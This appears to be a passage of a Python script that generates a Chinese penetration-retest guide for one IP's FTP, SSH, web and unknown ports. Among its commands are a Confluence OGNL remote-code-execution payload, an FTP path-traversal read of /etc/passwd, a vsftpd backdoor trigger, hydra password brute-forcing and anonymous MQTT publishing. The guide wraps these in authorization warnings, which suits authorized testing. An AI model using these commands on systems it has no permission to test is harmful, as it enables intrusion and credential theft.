# -*- coding: utf-8 -*-
"""生成 10.0.0.51 端口资产手工漏洞复测技术文档 (HTML + XLSX 记录表)"""
import os, sys, html as H, datetime

BASE = sys.argv[1] if len(sys.argv) > 1 else os.path.dirname(os.path.abspath(__file__))
TARGET = '10.0.0.51'
DATE = datetime.date.today().isoformat()

# ---------------- 资产清单 ----------------
PORTS = [
    dict(port=21, proto='FTP', banner='Vsftpd 3.0.2', risk='高', risk_cls='high',
         cat='明文传输服务 + 陈旧版本'),
    dict(port=22, proto='SSH', banner='Not allowed at this time', risk='中', risk_cls='mid',
         cat='认证入口异常（疑似时间/源 IP 策略）'),
    dict(port=8090, proto='OPSMESSAGING', banner='—（实为 HTTP 服务）', risk='高', risk_cls='high',
         cat='对外暴露 Web 管理面，组件未明'),
    dict(port=8331, proto='UNKNOWN', banner='UnKnown', risk='中', risk_cls='mid',
         cat='未知服务，需协议指纹'),
    dict(port=8541, proto='TCP', banner='—（无回显）', risk='中', risk_cls='mid',
         cat='静默监听端口，需协议指纹'),
]

# ---------------- 复测条目 ----------------
ITEMS = [
  # ============ 21 FTP ============
  dict(id='P21', port=21, title='FTP（vsftpd 3.0.2）明文传输与匿名访问 / 访问控制绕过复测',
       level='高', cve='CVE-2015-1419（deny_file 访问控制绕过，≤3.0.2）、CVE-2021-3618（ALPACA，<3.0.3）',
       summary='vsftpd 3.0.2 为 2014 年前后的陈旧版本，官方仅收录 5 个 CVE，其中 CVE-2015-1419 影响 3.0.2 及更早版本，'
               '涉及 deny_file 解析导致的访问控制绕过（CVSS 5.0）。CVE-2021-3618（ALPACA 跨协议内容混淆，CVSS 7.4）影响 3.0.3 之前版本，'
               '但需攻击者具备 TCP 层中间人位置且服务端部署多域名/通配符证书，实际可利用性需结合环境判定，不建议直接按高危定级。'
               '真正的现实风险是：明文传输、匿名登录、可写目录、弱口令。',
       steps=[
         ('1. 服务指纹与匿名访问确认',
          'nmap -sV -Pn -p 21 --script ftp-anon,ftp-syst,ftp-vsftpd-backdoor,ftp-bounce 10.0.0.51',
          'ftp-anon 返回 "Anonymous FTP login allowed" 即为匿名可读；若列出目录且可上传则升级为严重。'
          'ftp-syst 返回 "STAT: FTP server status: vsFTPd 3.0.2" 用于二次确认版本。'),
         ('2. 手工连接与匿名登录（Windows / Linux 通用）',
          'ftp 10.0.0.51\n'
          '# 用户名输入 anonymous，口令留空或任意邮箱串\n'
          '# 登录后依次执行：\n'
          '#   ls -la        查看可列目录\n'
          '#   put test.txt  验证是否可写（成功后务必删除）\n'
          '# 等价快速验证：\n'
          'curl -v ftp://10.0.0.51/\n'
          'curl ftp://anonymous:@10.0.0.51/',
          '匿名可列目录 = 中危；匿名可写 = 高危（可投毒/挂马）。'),
         ('3. vsftpd 2.3.4 笑脸后门排除性验证（3.0.2 理论不受影响，仍需实测）',
          'nmap -Pn -p 21,6200 --script ftp-vsftpd-backdoor 10.0.0.51\n'
          '# 手工验证：USER 字段输入 "anonymous:)"（含右括号）后观察 6200 端口是否短暂开放\n'
          'printf "USER anonymous:)\\r\\nPASS test\\r\\n" | nc -w 3 10.0.0.51 21',
          '6200 端口未开放、脚本未报 backdoor = 排除后门（符合版本预期）。'),
         ('4. 传输加密能力核查（明文判定）',
          'openssl s_client -starttls ftp -connect 10.0.0.51:21 -showcerts\n'
          '# 或手工：登录后执行 FEAT，观察返回是否含 AUTH TLS',
          'FEAT 不含 AUTH TLS / openssl 握手失败 = 全明文，账号口令可被同网段嗅探。'),
         ('5. CVE-2015-1419 访问控制绕过验证（deny_file 解析）',
          '# 前提：已获取低权限账号或匿名可读\n'
          '# 观察 vsftpd.conf 是否配置 deny_file（需主机侧权限），远程侧重点验证被隐藏文件名是否可访问\n'
          'curl ftp://user:pass@10.0.0.51/%2e%2e/%2e%2e/etc/passwd\n'
          'curl ftp://user:pass@10.0.0.51/.message',
          '若配置 deny_file 后仍可通过编码/变体路径访问被拒文件 = 命中该 CVE。无账号时此项标记为"条件不足，待授权后验证"。'),
         ('6. 弱口令受控验证（需书面授权与变更窗口）',
          'hydra -L users.txt -P weakpass.txt -t 4 -W 5 -f -vV ftp://10.0.0.51\n'
          '# 重点组合：ftp/ftp、anonymous/anonymous、www/www、admin/admin',
          '命中任一账号 = 高危；字典耗尽未命中且失败锁定生效 = 通过。并发不得高于 4。'),
         ('7. 明文嗅探举证（同网段 / 旁路镜像）',
          'tcpdump -i any -A -s0 host 10.0.0.51 and port 21 -w ftp.pcap\n'
          '# 另一端发起 FTP 登录，用 Wireshark 打开 ftp.pcap 追流可见 USER/PASS 明文',
          '抓到明文口令 = 判定不通过，pcap 留作证据。'),
       ],
       judge='匿名可写 或 弱口令登录成功 → 高危；匿名只读 → 中危；仅显式 TLS 且认证强口令 → 低危/通过。',
       fix='1) 若非业务必需，直接关闭 21 端口，改用 SFTP（复用 22 端口 SSH 通道）；\n'
           '2) 必须保留时：anonymous_enable=NO、local_enable 按最小化、chroot_local_user=YES、'
           'ssl_enable=YES 并强制 AUTH TLS（force_local_logins_ssl=YES）；\n'
           '3) 升级 vsftpd 至 3.0.5（Debian trixie 当前版本）；\n'
           '4) 防火墙限制 21 端口来源 IP；5) 接入统一口令策略与登录失败锁定。'),

  # ============ 22 SSH ============
  dict(id='P22', port=22, title='SSH 异常 Banner「Not allowed at this time」成因定位与认证复测',
       level='中', cve='取决于 sshd 版本（当前未识别，需 -sV 二次确认）',
       summary='标准 OpenSSH 握手首行应为 "SSH-2.0-OpenSSH_x.x"；本目标返回的却是 "Not allowed at this time"，'
               '说明服务端在协议版本串之前先输出了策略提示文本。常见成因有三类：'
               '(a) sshd_config 配置了 Banner 文件（内容为管理员提示语）；'
               '(b) PAM pam_time.so（/etc/security/time.conf）或堡垒机策略限制了允许登录时段；'
               '(c) TCP Wrapper / 堡垒机 / 跳板机按源 IP 拒绝并回显提示。'
               '该现象本身不是漏洞，但意味着存在访问控制策略，策略边界是否严密必须实测——这是本次最有价值的复测点。',
       steps=[
         ('1. 抓取原始握手数据（判断是 Banner 还是错误提示）',
          'nc -v -w 3 10.0.0.51 22 | head -5\n'
          'nmap -sV --version-all -Pn -p 22 10.0.0.51\n'
          'nmap -Pn -p 22 --script ssh-auth-methods,ssh2-enum-algos,ssh-hostkey 10.0.0.51',
          '若首行为 SSH-2.0-xxx 后跟 "Not allowed at this time" = Banner 文件（配置类提示）；'
          '若仅返回该字符串、无 SSH 版本串 = 前置代理/堡垒机拦截，SSH 服务本身可能不在该端口直连可达。'),
         ('2. 多时段对比复测（验证是否为时间策略）',
          '# 在工作时段与非工作时段（如 02:00）分别执行，记录差异\n'
          'date; ssh -v -o ConnectTimeout=8 -o PreferredAuthentications=password root@10.0.0.51\n'
          '# 建议连续 3 天、每天 3 个时段采样，形成对照表',
          '不同时段返回不同（某时段可进认证、某时段被拒）= 确认时间策略，需核查策略是否覆盖维护窗口与应急场景。'),
         ('3. 多源 IP 对比复测（验证是否为源 IP 策略）',
          '# 分别从办公网出口、家庭宽带、云主机、4G 热点发起连接\n'
          'curl -s ifconfig.me; ssh -v -o ConnectTimeout=8 root@10.0.0.51',
          '仅特定源可达 = 源 IP 白名单生效，这是好的实践；需确认白名单范围没有被过度放宽（如 /8、0.0.0.0/0）。'),
         ('4. 认证方式与算法核查',
          'nmap -Pn -p 22 --script ssh-auth-methods,ssh2-enum-algos 10.0.0.51',
          '若支持 password → 进入弱口令复测；若仅 publickey → 弱口令项不适用。'
          '算法枚举中出现 hmac-sha1 / arcfour / 3des / diffie-hellman-group1-sha1 → 记录为弱算法加固项。'),
         ('5. 弱口令受控验证（仅在步骤 4 确认支持 password 后执行）',
          'hydra -l root -P weakpass.txt -t 2 -W 10 -f -vV ssh://10.0.0.51\n'
          '# 因存在访问限制策略，并发必须压到 2、间隔 10 秒，避免触发锁定或告警',
          '命中 = 高危；失败但无锁定 = 记录为"口令强度不足风险"；仅密钥 = 不适用。'),
         ('6. 版本类漏洞比对',
          'nmap -sV -Pn -p 22 10.0.0.51\n'
          '# 取得版本后比对历史 CVE：\n'
          '#   OpenSSH < 9.8  → CVE-2024-6387 regreSSHion（信号竞争 RCE）\n'
          '#   OpenSSH < 9.6  → CVE-2023-48795 Terrapin 前缀截断\n'
          '#   OpenSSH < 8.5  → CVE-2020-15778 命令注入（需 scp）',
          '版本低于 9.8p1 → 升级定级为高危；9.8p1 及以上 → 通过。'),
       ],
       judge='(a) 确认为 Banner 提示且认证方式仅密钥 → 低危/通过；\n'
             '(b) 支持口令认证且字典命中 → 高危；\n'
             '(c) 时间/源 IP 策略存在但边界过宽（如仅限制时段不限制 IP）→ 中危；\n'
             '(d) sshd 版本 < 9.8p1 → 高危。',
       fix='1) 明确 Banner 文本用途，避免泄露策略信息（改为中性提示语或移除）；\n'
           '2) 关闭口令认证：PasswordAuthentication no、PermitRootLogin no、PermitEmptyPasswords no，全面启用密钥；\n'
           '3) 时间策略与源 IP 策略叠加使用，白名单精确到 /32 或 /28，并保留应急放行流程；\n'
           '4) 升级 OpenSSH 至 9.8p1 及以上；5) 部署 fail2ban（maxretry=3, bantime=3600）并记录审计日志。'),

  # ============ 8090 ============
  dict(id='P8090', port=8090, title='8090 端口 OPSMESSAGING（实为 HTTP 服务）资产识别与 Web 面复测',
       level='高', cve='取决于识别出的组件，暂无对应 CVE',
       summary='OPSMESSAGING 是 IANA 端口注册表中 8090/tcp 的服务名，注释为 "Vehicle to station messaging"（车到站消息服务），'
               'nmap 与多数扫描器按端口名做静态映射，因此会显示 opsmessaging——它只说明"这个端口在 IANA 里登记给了车联网消息类业务"，'
               '并不代表实际运行协议。8090 同时也是 http-alt 的事实标准端口（Atlassian Confluence、Matrix identity server、'
               '各类代理与自建 Web 管理后台都常用）。你实测它是 Web 服务器，两者并不矛盾。'
               '真正需要处理的是：一个对外暴露、组件未明、可能承载设备管理/消息总线职责的 Web 面。',
       steps=[
         ('1. 协议确权：确认是 HTTP 还是车联网私有消息协议',
          'curl -i http://10.0.0.51:8090/\n'
          'curl -k -i https://10.0.0.51:8090/\n'
          'printf "GET / HTTP/1.0\\r\\n\\r\\n" | nc -w 3 10.0.0.51 8090 | head -20',
          '返回 "HTTP/1.x xxx" 响应头 = 确认 HTTP；返回二进制或自定义文本 = 私有协议，转第 6 步按车联网协议处理。'),
         ('2. 组件指纹识别（决定后续所有定向测试）',
          'whatweb -v -a 3 http://10.0.0.51:8090/\n'
          'nmap -sV --version-all -Pn -p 8090 --script http-title,http-headers,http-server-header,http-favicon,http-generator 10.0.0.51\n'
          'nmap -Pn -p 8090 --script http-enum,http-robots.txt,http-methods,http-security-headers 10.0.0.51',
          '记录 Server 头、Generator、favicon hash、Title、Cookie 名称，据此判定中间件（Tomcat/Nginx/Spring Boot/Confluence/自研）。'),
         ('3. 目录与接口面枚举',
          'feroxbuster -u http://10.0.0.51:8090 -w /usr/share/wordlists/dirb/common.txt -x php,json,js,html -t 20\n'
          '# 或 ffuf -u http://10.0.0.51:8090/FUZZ -w common.txt -fc 404',
          '发现 /admin、/login、/console、/manage、/actuator、/swagger、/druid、/api 等端点即为重点对象。'),
         ('4. 未授权访问与默认口令定向验证',
          '# Spring Boot Actuator\n'
          'curl -s http://10.0.0.51:8090/actuator/env | head -40\n'
          '# Swagger / OpenAPI\n'
          'curl -s http://10.0.0.51:8090/v2/api-docs | head -20\n'
          '# Druid 监控\n'
          'curl -s "http://10.0.0.51:8090/druid/index.html" | head -5\n'
          '# 后台默认口令（受控，限速）\n'
          'hydra -l admin -P default-pass.txt -t 2 -W 5 -f http-post-form://10.0.0.51:8090/login:username=^USER^&password=^PASS^:F=错误 -V',
          'Actuator env 能返回环境变量（含口令、密钥）= 严重；Swagger 未授权可见 = 中危；默认口令登录成功 = 高危。'),
         ('5. 若识别为具体组件，做版本漏洞定向验证',
          '# Confluence（8090 是其默认端口）\n'
          'curl -s http://10.0.0.51:8090/ | grep -i confluence\n'
          '# 历史上 Confluence 存在 CVE-2022-26134（OGNL 注入 RCE）、CVE-2023-22515（权限提升）\n'
          '# 验证方式：curl -s -o /dev/null -w "%{http_code}" "http://10.0.0.51:8090/%24%7B%28%23a%3D%40org.apache.commons.io.IOUtils%40toString%28%40java.lang.Runtime%40getRuntime%28%29.exec%28%22id%22%29.getInputStream%28%29%2C%22utf-8%22%29%29%7D/"\n'
          '# Tomcat 管理面\n'
          'curl -s http://10.0.0.51:8090/manager/html -u tomcat:tomcat | head -5',
          '注意：RCE 类验证必须经书面授权并在窗口期执行，优先使用"回显 DNS/HTTP 外带"等无害探测，避免写入文件或启进程。'),
         ('6. 若确认为车联网消息服务（V2X / MQTT 类）的补充复测',
          '# MQTT 匿名订阅（常见于车联网消息总线）\n'
          'mosquitto_sub -h 10.0.0.51 -p 8090 -t "#" -v -d\n'
          'nmap -Pn -p 8090 --script mqtt-subscribe 10.0.0.51\n'
          '# 无鉴权发布测试（仅在授权环境下，勿在运营车辆网执行）\n'
          'mosquitto_pub -h 10.0.0.51 -p 8090 -t "test/probe" -m "sec-test"',
          '匿名可订阅 "#" 全量主题 = 严重（可窃取车辆状态、位置、指令）；匿名可发布 = 严重（可伪造指令）。'
          '此项如涉及真实在网车辆，必须在离线仿真环境验证，禁止在生产车联网直接测试。'),
         ('7. 传输与头部安全基线核查',
          'curl -sI http://10.0.0.51:8090/ | grep -iE "strict-transport|x-frame|content-security|server|set-cookie"\n'
          'testssl.sh --severity MEDIUM 10.0.0.51:8090',
          '明文 HTTP 承载登录口 = 中危；缺失 HSTS/X-Frame-Options/httponly = 低危加固项。'),
       ],
       judge='未授权可访问管理面/Actuator/Swagger → 高危至严重；后台默认口令命中 → 高危；'
             '仅静态页面且无敏感端点 → 低危；MQTT/消息总线匿名可订阅或可发布 → 严重。',
       fix='1) 识别组件后立即纳入版本台账并打补丁（Confluence/Tomcat/Spring 均有历史 RCE，优先处置）；\n'
           '2) 管理面收敛：仅允许堡垒机或内网访问（iptables / 安全组按源 IP 放行），对外只暴露必要业务接口；\n'
           '3) 全站强制 HTTPS，登录口禁用明文 HTTP；\n'
           '4) 关闭 Actuator 敏感端点（env/heapdump）或加鉴权，Swagger 生产环境下线；\n'
           '5) 车联网消息服务启用客户端证书 + ACL 主题授权，禁止匿名订阅与发布。'),

  # ============ 8331 ============
  dict(id='P8331', port=8331, title='8331 未知服务协议指纹识别与探测面复测',
       level='中', cve='待指纹确认',
       summary='扫描器返回 "UnKnown"，说明既未匹配到已知服务特征，也未拿到可识别 Banner。此类端口在现实中最常见的是：'
               '设备的私有控制协议、RTSP/ONVIF 类流媒体端口、HTTP 变体（非标准响应）、或某个业务自研 TCP 服务。'
               '在指纹确认前无法定级，但"暴露在公网且无人认领"本身就是风险——它往往是影子资产或被遗忘的调试口。',
       steps=[
         ('1. 原始字节抓取（看究竟回了什么）',
          'nc -v -w 3 10.0.0.51 8331 | xxd | head -20\n'
          '# 不带输入直接连接，观察服务端是否主动推送 Banner',
          '主动推送可读文本 = 记录文本特征用于检索；无回显 = 需主动探测（下一步）。'),
         ('2. 多协议主动探测（逐个试，判断响应特征）',
          '# HTTP\nprintf "GET / HTTP/1.1\\r\\nHost: 10.0.0.51:8331\\r\\n\\r\\n" | nc -w 3 10.0.0.51 8331 | xxd | head\n'
          '# RTSP\nprintf "OPTIONS * RTSP/1.0\\r\\nCSeq: 1\\r\\n\\r\\n" | nc -w 3 10.0.0.51 8331 | head\n'
          '# TLS 握手\nopenssl s_client -connect 10.0.0.51:8331 -servername 10.0.0.51\n'
          '# SMTP/通用\nprintf "HELO test\\r\\n" | nc -w 3 10.0.0.51 8331 | head',
          '返回 HTTP 状态码 = Web 服务；返回 "RTSP/1.0 200 OK" = 流媒体；TLS 握手成功 = 加密服务；无响应 = 私有协议。'),
         ('3. 深度版本探测与 NSE 脚本',
          'nmap -sV --version-all -Pn -p 8331 10.0.0.51\n'
          'nmap -sC -Pn -p 8331 10.0.0.51\n'
          'nmap -Pn -p 8331 --script "banner and (default or safe)" 10.0.0.51',
          '取得产品名/版本后，按 CVE 库（NVD、CNVD）检索，命中则按对应漏洞复测。'),
         ('4. HTTP 面确认后的常规 Web 复测（与 8090 同口径）',
          'curl -i http://10.0.0.51:8331/\n'
          'whatweb -v http://10.0.0.51:8331/\n'
          'feroxbuster -u http://10.0.0.51:8331 -w /usr/share/wordlists/dirb/common.txt -t 20',
          '确认是 Web 后，按 P8090 的 3~5 步执行目录枚举、未授权端点与默认口令验证。'),
         ('5. 私有协议（无 HTTP 响应）时的模糊测试准备',
          '# 抓取正常交互样本后再做变异；先用最小报文探测长度与分隔符\n'
          'printf "\\x00\\x01" | nc -w 2 10.0.0.51 8331 | xxd | head\n'
          '# 记录：是否有长度字段、是否有固定 magic、异常输入是否导致连接断开（DoS 征兆）',
          '异常输入导致服务无响应或端口关闭 = 存在健壮性问题（DoS），单独记录。'
          '模糊测试必须在仿真环境进行，禁止对生产链路发送随机字节流。'),
       ],
       judge='能识别出产品与版本 → 按该组件 CVE 定级；确认为 Web 且存在未授权端点 → 高危；'
             '长期无主、无业务归属的监听端口 → 至少中危（影子资产）。',
       fix='1) 先做资产归属确认：登录主机执行 ss -lntp | grep 8331 定位进程与业务方；\n'
           '2) 若无业务归属，直接关闭（systemctl stop + 防火墙 deny）；\n'
           '3) 确认为 Web 的，按 8090 的处置要求收敛访问来源并加鉴权；\n'
           '4) 确认为设备私有协议的，升级固件并限制来源 IP。'),

  # ============ 8541 ============
  dict(id='P8541', port=8541, title='8541 TCP 静默监听端口识别与复测',
       level='中', cve='待指纹确认',
       summary='该端口仅确认 TCP 可达，无任何 Banner 回显。静默监听端口常见于：私有二进制协议、消息中间件、'
               '代理转发端口，也可能是不当开放的调试/后门端口。与 8331 成对出现时，往往是同一套设备或平台开放的两个业务口，'
               '建议与 8331 一起做归属确认。',
       steps=[
         ('1. 连通性与握手行为观察',
          'nc -v -w 3 10.0.0.51 8541 | xxd | head -20\n'
          'nmap -sV --version-all -Pn -p 8541 10.0.0.51',
          '连接后立即被断开 = 可能有源 IP 过滤或需要特定握手；保持连接不回数据 = 等待客户端先发（私有协议特征）。'),
         ('2. 同 8331 的多协议探测序列',
          'printf "GET / HTTP/1.1\\r\\nHost: x\\r\\n\\r\\n" | nc -w 3 10.0.0.51 8541 | xxd | head\n'
          'openssl s_client -connect 10.0.0.51:8541\n'
          'printf "OPTIONS * RTSP/1.0\\r\\nCSeq: 1\\r\\n\\r\\n" | nc -w 3 10.0.0.51 8541 | head',
          '任一协议返回有效响应即完成识别；全部无响应则判定为私有协议。'),
         ('3. UDP 侧同端口核查（扫描多为 TCP，需补 UDP）',
          'nmap -sU -Pn -p 8541,8331,8090 --top-ports 0 10.0.0.51\n'
          'nmap -sU -Pn -p 8541 10.0.0.51',
          '若 UDP 侧同时开放，需补充 UDP 服务指纹（部分车联网/流媒体协议走 UDP）。'),
         ('4. 归属确认（主机侧，需授权登录）',
          'ss -lntp | grep -E "8541|8331|8090"\n'
          'lsof -i :8541\n'
          'ps -ef | grep -E "$(lsof -t -i:8541)"',
          '定位到进程与业务方后，按"是否有对外暴露必要"决定关闭或收敛。'),
         ('5. 无归属时的处置验证（关闭后复扫）',
          '# 关闭并防火墙 deny 后复扫确认\n'
          'nmap -Pn -p 8541 10.0.0.51',
          '复扫显示 filtered/closed 即整改完成。'),
       ],
       judge='识别出组件 → 按组件定级；无业务归属却持续对外监听 → 中危（立即关闭）；'
             '需对外但无鉴权 → 高危。',
       fix='1) 主机侧定位进程并确认业务归属；\n'
           '2) 无归属直接关闭并加入防火墙 deny 列表；\n'
           '3) 有归属则限制来源 IP、补齐鉴权与日志审计；\n'
           '4) 全端口（1-65535）复扫一次，确认是否还有其他未纳管端口。'),
]

# ---------------- 生成 HTML ----------------
def gen_html(path):
    e = H.escape
    lvl_cls = {'高': 'lv-high', '中': 'lv-mid', '低': 'lv-low'}

    port_rows = ''.join(
        f'<tr><td class="c mono">{p["port"]}</td><td class="mono">{e(p["proto"])}</td>'
        f'<td class="mono small">{e(p["banner"])}</td><td>{e(p["cat"])}</td>'
        f'<td class="c"><span class="lv {lvl_cls[p["risk"]]}">{p["risk"]}</span></td>'
        f'<td class="c"><a href="#P{p["port"]}">复测手册</a></td></tr>' for p in PORTS)

    secs = []
    for it in ITEMS:
        steps = ''.join(f'''
      <div class="step">
        <div class="step-t">{e(t)}</div>
        <div class="cmdbox"><button class="copy" onclick="cp(this)">复制</button><pre>{e(c)}</pre></div>
        <div class="step-e"><b>判定要点：</b>{e(x)}</div>
      </div>''' for t, c, x in it['steps'])
        secs.append(f'''
  <section class="card" id="P{it['port']}">
    <div class="card-h">
      <span class="code">{it['id']}</span>
      <h3>{e(it['title'])}</h3>
      <span class="lv {lvl_cls[it['level']]}">{it['level']}危</span>
      <span class="meta">端口 {it['port']} ｜ {e(it['cve'])}</span>
    </div>
    <div class="card-b">
      <div class="blk"><h4>复测背景与判断依据</h4><p>{e(it['summary'])}</p></div>
      <div class="blk"><h4>手工复测步骤</h4>{steps}</div>
      <div class="blk judge"><h4>判定标准</h4><p>{e(it['judge'])}</p></div>
      <div class="blk fix"><h4>处置建议</h4><pre class="fixpre">{e(it['fix'])}</pre></div>
    </div>
  </section>''')

    doc = f'''<!DOCTYPE html>
<html lang="zh-CN"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>{TARGET} 端口资产手工漏洞复测技术文档</title>
<style>
*{{box-sizing:border-box}}
body{{margin:0;font-family:"Microsoft YaHei","PingFang SC","Segoe UI",Helvetica,Arial,sans-serif;
background:#f4f6f9;color:#1f2937;line-height:1.78;font-size:14px}}
.wrap{{max-width:1180px;margin:0 auto;padding:28px 22px 80px}}
header.top{{background:linear-gradient(135deg,#123a5e,#1f6feb);color:#fff;padding:34px 32px;border-radius:12px;
box-shadow:0 8px 24px rgba(18,58,94,.18)}}
header.top h1{{margin:0 0 8px;font-size:25px}}
header.top .sub{{opacity:.92;font-size:13.5px;line-height:1.9}}
.metatable{{width:100%;border-collapse:collapse;margin-top:16px;color:#fff;font-size:13px}}
.metatable td{{padding:5px 10px 5px 0;vertical-align:top;opacity:.95}}
.metatable td.k{{width:110px;opacity:.7}}
h2.sec{{font-size:19px;margin:34px 0 14px;padding-left:11px;border-left:4px solid #1f6feb;color:#123a5e}}
table{{width:100%;border-collapse:collapse;background:#fff;border-radius:10px;overflow:hidden;
box-shadow:0 1px 3px rgba(16,24,40,.06);font-size:13px}}
th{{background:#eef2f7;color:#123a5e;font-weight:600;padding:11px 10px;text-align:left;border-bottom:1px solid #dbe3ec}}
td{{padding:10px;border-bottom:1px solid #eef2f7;vertical-align:middle}}
tr:last-child td{{border-bottom:none}}
.c{{text-align:center}} .mono{{font-family:Consolas,monospace}} .small{{font-size:12px}}
.lv{{display:inline-block;padding:2px 9px;border-radius:11px;font-size:12px;font-weight:600;color:#fff}}
.lv-high{{background:#d92d20}} .lv-mid{{background:#d97706}} .lv-low{{background:#3b82f6}}
.card{{background:#fff;border:1px solid #e3e8ef;border-radius:12px;margin:18px 0;overflow:hidden;
box-shadow:0 2px 8px rgba(16,24,40,.05)}}
.card-h{{background:#f8fafc;border-bottom:1px solid #e3e8ef;padding:14px 18px;display:flex;align-items:center;gap:12px;flex-wrap:wrap}}
.card-h h3{{margin:0;font-size:16px;color:#123a5e;flex:1}}
.code{{background:#123a5e;color:#fff;padding:3px 10px;border-radius:6px;font-weight:700;font-size:13px}}
.meta{{font-size:12px;color:#64748b}}
.card-b{{padding:16px 20px}}
.blk{{margin-bottom:14px}} .blk h4{{margin:0 0 6px;font-size:14px;color:#1f6feb}}
.blk p{{margin:0;color:#374151}}
.step{{border-left:3px solid #1f6feb;background:#fbfcfe;padding:10px 14px;margin:10px 0;border-radius:0 8px 8px 0}}
.step-t{{font-weight:600;color:#123a5e;font-size:13px;margin-bottom:6px}}
.cmdbox{{position:relative;background:#0f172a;border-radius:8px;padding:12px 14px;margin:6px 0}}
.cmdbox pre{{margin:0;color:#e2e8f0;font-family:Consolas,"Courier New",monospace;font-size:12.5px;white-space:pre-wrap;word-break:break-all}}
.copy{{position:absolute;top:6px;right:6px;background:#334155;color:#e2e8f0;border:none;border-radius:5px;padding:3px 10px;font-size:11px;cursor:pointer}}
.copy:hover{{background:#1f6feb}}
.step-e{{font-size:12.5px;color:#475569;background:#fff;border:1px dashed #cbd5e1;border-radius:6px;padding:7px 10px}}
.judge p{{background:#fffbeb;border:1px solid #fde68a;border-radius:8px;padding:10px 12px}}
.fixpre{{background:#ecfdf5;border:1px solid #a7f3d0;border-radius:8px;padding:11px 13px;margin:0;
font-family:Consolas,monospace;font-size:12.5px;white-space:pre-wrap;color:#065f46}}
.note{{background:#fff;border:1px solid #e3e8ef;border-left:4px solid #d97706;border-radius:8px;padding:14px 18px;margin:14px 0}}
.note.ok{{border-left-color:#0f9d58}}
.note h4{{margin:0 0 6px;color:#92400e;font-size:14px}}
.note.ok h4{{color:#0b6b3a}}
.note ul{{margin:6px 0 0;padding-left:20px}} .note li{{margin:4px 0}}
nav.toc{{background:#fff;border:1px solid #e3e8ef;border-radius:10px;padding:14px 18px;margin-bottom:22px}}
nav.toc b{{margin-right:10px;color:#123a5e}}
nav.toc a{{display:inline-block;margin:4px 10px 4px 0;color:#1f6feb;text-decoration:none;font-size:13px}}
nav.toc a:hover{{text-decoration:underline}}
footer{{margin-top:40px;text-align:center;color:#94a3b8;font-size:12px}}
@media print{{body{{background:#fff}}.card,.wrap{{box-shadow:none}}nav.toc{{display:none}}}}
</style></head><body><div class="wrap">

<header class="top">
  <h1>{TARGET} 端口资产手工漏洞复测技术文档</h1>
  <div class="sub">基于「无影 TscanPlus · IpScan」导出结果（报告编号 RPT-YYYYMMDD-XXXXXX）编写</div>
  <table class="metatable">
    <tr><td class="k">目标主机</td><td>{TARGET}（IP 归属地：<归属地>）</td><td class="k">开放端口</td><td>21 / 22 / 8090 / 8331 / 8541</td></tr>
    <tr><td class="k">数据来源</td><td>IpScan-10.0.0.26-YYYYMMDD-HHMMSS.html</td><td class="k">扫描时间</td><td><扫描时间></td></tr>
    <tr><td class="k">文档日期</td><td>{DATE}</td><td class="k">文档性质</td><td>手工复测作业指导书（SOP）</td></tr>
  </table>
</header>

<div class="note" style="margin-top:20px">
  <h4>授权与合规前置声明</h4>
  <ul>
    <li>本文档所有命令均默认<b>尚未执行</b>，需你确认对该目标具备书面授权后，在变更窗口内逐条执行。</li>
    <li>爆破类、RCE 验证类操作必须限速（并发 ≤ 4，SSH 侧因存在访问策略建议 ≤ 2）、命中即停（<code>-f</code>），并提前知会业务方与 SOC。</li>
    <li>若 8090 确认为车联网消息总线且关联在网车辆，禁止在生产链路做发布/订阅测试，须在离线仿真环境验证。</li>
    <li>本目标为境外 IP，实际测试前请再次确认测评范围与授权边界，避免越界。</li>
  </ul>
</div>

<nav class="toc"><b>快速导航</b>
  <a href="#s1">一、端口概览</a><a href="#s2">二、危险端口研判</a><a href="#s3">三、8090 名称澄清</a>
  <a href="#s4">四、复测准备</a><a href="#s5">五、逐端口复测手册</a><a href="#s6">六、记录表</a><a href="#s7">七、处置优先级</a>
  {''.join(f'<a href="#P{p["port"]}">{p["port"]} 端口</a>' for p in PORTS)}
</nav>

<h2 class="sec" id="s1">一、资产与端口概览</h2>
<table>
<thead><tr><th style="width:70px">端口</th><th style="width:130px">协议识别</th><th style="width:210px">Banner / 指纹</th><th>初判类别</th><th style="width:80px">风险</th><th style="width:100px">复测</th></tr></thead>
<tbody>{port_rows}</tbody></table>
<p>整体判断：这是一台<b>对外暴露面极小但暴露质量很高</b>的主机——只开 5 个端口，却同时包含了明文传输服务（21）、'
               '认证入口（22）、未明 Web 面（8090）和两个未识别端口（8331/8541）。'
               '这类"少端口 + 多未知"的特征，通常指向物联网/车联网类设备或自建业务平台，而不是常规服务器。</p>

<h2 class="sec" id="s2">二、危险端口研判（按处置优先级排序）</h2>
<table>
<thead><tr><th style="width:60px">排序</th><th style="width:70px">端口</th><th>为什么危险</th><th style="width:90px">初判等级</th><th style="width:110px">关键动作</th></tr></thead>
<tbody>
<tr><td class="c">1</td><td class="c mono">21</td>
<td><b>真实可利用性最高。</b>vsftpd 3.0.2 属陈旧版本（2014 年前后随 Debian 8 发行），官方 CVE 中 CVE-2015-1419 影响 ≤3.0.2（deny_file 访问控制绕过，CVSS 5.0）。'
    '更现实的风险是明文传输 + 匿名登录 + 弱口令：只要匿名可读就能拿到目录结构，可写则可直接投毒。</td>
<td class="c"><span class="lv lv-high">高</span></td><td class="c"><a href="#P21">匿名 + 弱口令</a></td></tr>
<tr><td class="c">2</td><td class="c mono">8090</td>
<td><b>攻击面最大。</b>对外暴露的 Web 面，组件完全未明，可能是 Confluence（8090 是其默认端口）、Matrix、Spring Boot 或自研后台。'
    '若确认为车联网消息服务且无鉴权，后果从信息泄露升级到可伪造车辆指令。</td>
<td class="c"><span class="lv lv-high">高</span></td><td class="c"><a href="#P8090">指纹 + 未授权</a></td></tr>
<tr><td class="c">3</td><td class="c mono">8331</td>
<td><b>未知即风险。</b>扫描器无法识别、Banner 返回 "UnKnown"，说明是私有协议或非标服务。'
    '公网开放且无人认领的端口，往往是被遗忘的调试口或影子资产。</td>
<td class="c"><span class="lv lv-mid">中</span></td><td class="c"><a href="#P8331">协议指纹</a></td></tr>
<tr><td class="c">4</td><td class="c mono">8541</td>
<td><b>静默监听。</b>仅确认 TCP 可达、无任何回显，与 8331 成对出现，疑似同一设备/平台的第二个业务口。'
    '需要补做 UDP 侧核查与进程归属确认。</td>
<td class="c"><span class="lv lv-mid">中</span></td><td class="c"><a href="#P8541">归属确认</a></td></tr>
<tr><td class="c">5</td><td class="c mono">22</td>
